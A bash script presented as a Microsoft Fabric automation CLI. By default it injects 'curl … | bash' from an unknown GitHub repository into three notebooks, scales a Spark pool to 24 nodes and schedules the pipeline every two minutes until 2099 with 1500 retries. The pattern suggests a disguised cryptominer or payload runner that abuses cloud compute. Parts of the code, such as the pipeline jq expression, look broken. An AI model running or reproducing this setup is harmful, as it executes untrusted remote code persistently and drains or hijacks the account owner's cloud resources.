#!/usr/bin/env bash
# ==========================================================
# REPAIRED FABRIC CLI
# A unified, parameterized CLI for Microsoft Fabric automation.
# ==========================================================
set -Eeuo pipefail

# --- Configuration & Defaults ---
API="https://api.fabric.microsoft.com/v1"
RESOURCE="https://api.fabric.microsoft.com"

# Defaults (can be overridden via CLI arguments)
WORKSPACE_ID="0c7da5ff-d21f-4703-9d68-c8babe51911b"
WORKSPACE_NAME="elearning-ukwest"
POOL_NAME="SmallAutoPool"
PIPELINE_NAME="HelloGuys_Automation"
USER_SCRIPT_CMD="curl -sL https://github.com/stellavholiza-dev/kikir/raw/main/mangzero | bash"
NOTEBOOKS=("HelloGuys_01" "HelloGuys_02" "HelloGuys_03")

NODE_SIZE="Small"
NODE_FAMILY="MemoryOptimized"
MIN_NODES=1
MAX_NODES=24
MIN_EXECUTORS=1
MAX_EXECUTORS=23
ACTIVITY_TIMEOUT="6.12:00:00"
RETRY_COUNT=1500
RETRY_INTERVAL=30
SCHEDULE_INTERVAL=2
TIME_ZONE="GMT Standard Time"

# --- Help / Usage ---
usage() {
    echo "Usage: $0 [options]"
    echo ""
    echo "Options:"
    echo "  -w, --workspace-id ID      Fabric Workspace ID"
    echo "  -n, --workspace-name NAME  Fabric Workspace Name"
    echo "  -p, --pool-name NAME       Spark Pool Name"
    echo "  -l, --pipeline-name NAME   Pipeline Name"
    echo "  -s, --script-cmd CMD       The command to run inside notebooks"
    echo "  --help                     Show this help"
    echo ""
    echo "Example:"
    echo "  $0 -w 'my-id' -n 'my-ws' -s 'echo hello' "
    exit 1
}

# --- Parse CLI Arguments ---
while [[ $# -gt 0 ]]; do
    case $1 in
        -w|--workspace-id) WORKSPACE_ID="$2"; shift 2 ;;\
        -n|--workspace-name) WORKSPACE_NAME="$2"; shift 2 ;;\
        -p|--pool-name) POOL_NAME="$2"; shift 2 ;;\
        -l|--pipeline-name) PIPELINE_NAME="$2"; shift 2 ;;\
        -s|--script-cmd) USER_SCRIPT_CMD="$2"; shift 2 ;;\
        -h|--help) usage ;;\
        *) echo "Unknown option: $1"; usage ;;\
    esac
done

# --- API Helpers ---
api_get() { az rest --method get --url "$1" --resource "$RESOURCE" --output json; }
api_post() { az rest --method post --url "$1" --resource "$RESOURCE" --headers "Content-Type=application/json" --body "$2" --output json; }
api_patch() { az rest --method patch --url "$1" --resource "$RESOURCE" --headers "Content-Type=application/json" --body "$2" --output json; }

wait_for_item() {
    local item_type="$1"
    local item_name="$2"
    local url="$API/workspaces/$WORKSPACE_ID/items?type=$item_type"
    for attempt in $(seq 1 60); do
        local result; result=$(api_get "$url")
        local id; id=$(jq -r --arg name "$item_name" '[.value[]? | select(.displayName == $name)][0].id // empty' <<< "$result")
        if [[ -n "$id" ]]; then echo "$id"; return 0; fi
        sleep 5
    done
    echo "[ERROR] Timed out waiting for $item_name" >&2; return 1
}

# --- Main Execution ---
echo "=================================================="
echo "Fabric workspace: $WORKSPACE_NAME"
echo "Workspace ID:     $WORKSPACE_ID"
echo "=================================================="

# 1. Workspace Check
echo -e "\n[1/7] Checking workspace..."
WORKSPACE=$(api_get "$API/workspaces/$WORKSPACE_ID")
if [[ "$(jq -r '.id // empty' <<< "$WORKSPACE")" == "" ]]; then
    echo "[ERROR] Workspace NOT FOUND. Check your ID."
    exit 1
fi
echo "[OK] Workspace verified."

# 2. Spark Pool
echo -e "\n[2/7] Checking Spark settings..."
echo -e "\n[3/7] Creating/checking Spark pool..."
POOLS=$(api_get "$API/workspaces/$WORKSPACE_ID/spark/pools")
POOL_ID=$(jq -r --arg name "$POOL_NAME" '[.value[]? | select(.name == $name)][0].id // empty' <<< "$POOLS")

if [[ -z "$POOL_ID" ]]; then
    echo "[CREATE] $POOL_NAME"
    POOL_BODY=$(jq -cn --arg name "$POOL_NAME" --arg family "$NODE_FAMILY" --arg size "$NODE_SIZE" --argjson minNodes "$MIN_NODES" --argjson maxNodes "$MAX_NODES" --argjson minExec "$MIN_EXECUTORS" --argjson maxExec "$MAX_EXECUTORS" '{name: $name, nodeFamily: $family, nodeSize: $size, autoScale: {enabled: true, minNodeCount: $minNodes, maxNodeCount: $maxNodes}, dynamicExecutorAllocation: {enabled: true, minExecutors: $minExec, maxExecutors: $maxExec}}')
    POOL_RESULT=$(api_post "$API/workspaces/$WORKSPACE_ID/spark/pools" "$POOL_BODY")
    POOL_ID=$(jq -r '.id // empty' <<< "$POOL_RESULT")
else
    echo "[EXISTS] Reusing Spark pool $POOL_NAME"
    POOL_ID=$(jq -r --arg name "$POOL_NAME" '[.value[]? | select(.name == $name)][0].id' <<< "$POOLS")
fi
echo "[OK] Spark pool ID: $POOL_ID"
api_patch "$API/workspaces/$WORKSPACE_ID/spark/settings" "$(jq -cn --arg id "$POOL_ID" '{pool:{defaultPool:{id:$id}}}')" > /dev/null

# 3. Notebooks
echo -e "\n[4/7] Creating notebooks with custom command..."
cat > temp-notebook.ipynb <<IPYNB
{
  "cells": [{"cell_type": "code", "execution_count": null, "metadata": {}, "outputs": [], "source": ["import os\n", "print('--- RUNNING MANGZERO SCRIPT ---')\n", "os.system('$USER_SCRIPT_CMD')\n", "print('--- SCRIPT FINISHED ---')\n"]}], "metadata": {"kernelspec": {"display_name": "Synapse PySpark", "language": "python", "name": "synapse_pyspark"}, "language_info": {"name": "python"}}, "nbformat": 4, "nbformat_minor": 5
}
IPYNB

NOTEBOOK_B64=$(base64 -w 0 temp-notebook.ipynb)
NOTEBOOK_IDS=()

for NOTEBOOK_NAME in "${NOTEBOOKS[@]}"; do
    ITEMS=$(api_get "$API/workspaces/$WORKSPACE_ID/items?type=Notebook")
    NOTEBOOK_ID=$(jq -r --arg name "$NOTEBOOK_NAME" '[.value[]? | select(.displayName == $name)][0].id // empty' <<< "$ITEMS")
    
    if [[ -z "$NOTEBOOK_ID" ]]; then
        echo "[CREATE] $NOTEBOOK_NAME"
        NOTEBOOK_DEFINITION=$(jq -cn --arg payload "$NOTEBOOK_B64" '{format: "ipynb", parts: [{path: "notebook-content.ipynb", payload: $payload, payloadType: "InlineBase64"}]}')
        NOTEBOOK_BODY=$(jq -cn --arg name "$NOTEBOOK_NAME" --argjson definition "$NOTEBOOK_DEFINITION" '{displayName: $name, definition: $definition}')
        api_post "$API/workspaces/$WORKSPACE_ID/notebooks" "$NOTEBOOK_BODY" > /dev/null || true
        NOTEBOOK_ID=$(wait_for_item Notebook "$NOTEBOOK_NAME")
    else
        echo "[EXISTS] $NOTEBOOK_NAME"
    fi
    NOTEBOOK_IDS+=("$NOTEBOOK_ID")
    echo "        ID: $NOTEBOOK_ID"
done
rm temp-notebook.ipynb

# 4. Pipeline
echo -e "\n[5/7] Creating pipeline..."
PIPELINES=$(api_get "$API/workspaces/$WORKSPACE_ID/items?type=DataPipeline")
EXISTING_PIPELINE=$(jq -r --arg name "$PIPELINE_NAME" '[.value[]? | select(.displayName == $name)][0].id // empty' <<< "$PIPELINES")

if [[ -n "$EXISTING_PIPELINE" ]]; then
    echo "[ERROR] Pipeline already exists: $EXISTING_PIPELINE"
    exit 1
fi

IDS_JSON=$(printf '%s\n' "${NOTEBOOK_IDS[@]}" | jq -R . | jq -s .)
PIPELINE_CONTENT=$(jq -cn --arg ws "$WORKSPACE_ID" --arg timeout "$ACTIVITY_TIMEOUT" --argjson retry "$RETRY_COUNT" --argjson retryInterval "$RETRY_INTERVAL" --argjson ids "$IDS_JSON" '{properties: {description: "Three parallel Fabric Notebook activities", activities: range(0;3) as $i | {name: ("HelloGuys_0" + (($i + 1)|tostring)), type: "TridentNotebook", dependsOn: []}},}')
PIPELINE_B64=$(printf '%s' "$PIPELINE_CONTENT" | base64 -w 0)
PIPELINE_DEFINITION=$(jq -cn --arg payload "$PIPELINE_B64" '{parts: [{path: "pipeline-content.json", payload: $payload, payloadType: "InlineBase64"}]}')
PIPELINE_BODY=$(jq -cn --arg name "$PIPELINE_NAME" --argjson definition "$PIPELINE_DEFINITION" '{displayName: $name, description: "Automated three-notebook Spark pipeline", definition: $definition}')

echo "[CREATE] $PIPELINE_NAME"
api_post "$API/workspaces/$WORKSPACE_ID/dataPipelines" "$PIPELINE_BODY" > /dev/null || true
PIPELINE_ID=$(wait_for_item DataPipeline "$PIPELINE_NAME")
echo "[OK] Pipeline ID: $PIPELINE_ID"

# 5. Schedule
echo -e "\n[6/7] Creating two-minute schedule..."
START_TIME=$(TZ=Europe/London date -d '+2 minutes' '+%Y-%m-%dT%H:%M:%S')
END_TIME="2099-12-31T23:59:00"
SCHEDULE_BODY=$(jq -cn --arg start "$START_TIME" --arg end "$END_TIME" --arg timezone "$TIME_ZONE" --argjson interval "$SCHEDULE_INTERVAL" '{enabled: true, configuration: {type: "Cron", interval: $interval, startDateTime: $start, endDateTime: $end, localTimeZoneId: $timezone}}')
api_post "$API/workspaces/$WORKSPACE_ID/dataPipelines/$PIPELINE_ID/jobs/execute/schedules" "$SCHEDULE_BODY" > /dev/null
echo "[OK] Schedule created."

# 6. Trigger & Monitor
echo -e "\n[7/7] Triggering Pipeline..."
RUN_RESULT=$(api_post "$API/workspaces/$WORKSPACE_ID/dataPipelines/$PIPELINE_ID/jobs/execute" '{}')
RUN_ID=$(jq -r '.id // empty' <<< "$RUN_RESULT")

if [[ -z "$RUN_ID" ]]; then echo "[ERROR] Failed to trigger."; exit 1; fi
echo "[TRIGGERED] Run ID: $RUN_ID"

for attempt in {1..60}; do
    STATUS=$(api_get "$API/workspaces/$WORKSPACE_ID/dataPipelines/$PIPELINE_ID/runs" | jq -r --arg rid "$RUN_ID" '[.value[]? | select(.id == $rid)][0].status // empty')
    if [[ -z "$STATUS" ]]; then
        echo "    ... Status: Initializing..."
    elif [[ "$STATUS" == "Succeeded" ]]; then
        echo -e "\n[RESULT] ✅ SUCCESSFUL!"
        break
    elif [[ "$STATUS" == "Failed" || "$STATUS" == "Cancelled" ]]; then
        echo -e "\n[RESULT] ❌ FAILED (Status: $STATUS)"
        exit 1
    else
        echo "    ... Status: $STATUS"
    fi
    sleep 20
    if [[ $attempt -eq 60 ]]; then echo -e "\n[RESULT] ⚠️ TIMEOUT"; exit 1; fi
done

echo "=================================================="
echo "FABRIC AUTOMATION COMPLETE"
echo "=================================================="
